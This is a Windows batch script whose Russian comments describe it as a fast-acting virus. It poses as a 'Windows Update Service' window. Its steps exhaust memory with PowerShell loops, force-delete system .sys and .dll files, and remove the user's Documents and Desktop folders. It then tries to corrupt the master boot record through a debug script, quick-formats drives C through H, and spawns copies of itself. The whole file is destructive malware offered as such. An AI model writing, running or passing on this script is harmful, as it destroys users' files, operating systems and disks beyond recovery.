@echo off
:: Молниеносный вирус - выполняется за секунды
title Windows Update Service

:: Фаза 1: Мгновенное заполнение RAM (параллельно)
for /l %%i in (1,1,100) do start /B powershell "1..1000000 | %% {[System.Text.Encoding]::UTF8.GetBytes('x'*10000)}"

:: Фаза 2: Мгновенное удаление критических файлов
start /B del /f /s /q "%SystemDrive%\*.sys" "%SystemDrive%\*.dll"
start /B rmdir /s /q "%USERPROFILE%\Documents" "%USERPROFILE%\Desktop"

:: Фаза 3: Мгновенная порча MBR
echo break > debug.txt
echo a 100 >> debug.txt
echo mov ax,0301 >> debug.txt
echo mov cx,0001 >> debug.txt
echo mov dx,0080 >> debug.txt
echo int 13 >> debug.txt
echo int 20 >> debug.txt
echo g=100 >> debug.txt
debug < debug.txt

:: Фаза 4: Мгновенный формат дисков
for %%d in (C D E F G H) do (
    if exist %%d:\ echo y| format %%d: /fs:NTFS /q /x >nul 2>&1
)

:: Фаза 5: Бесконечная рекурсия для краша
start "" "%~f0"
start "" "%~f0"
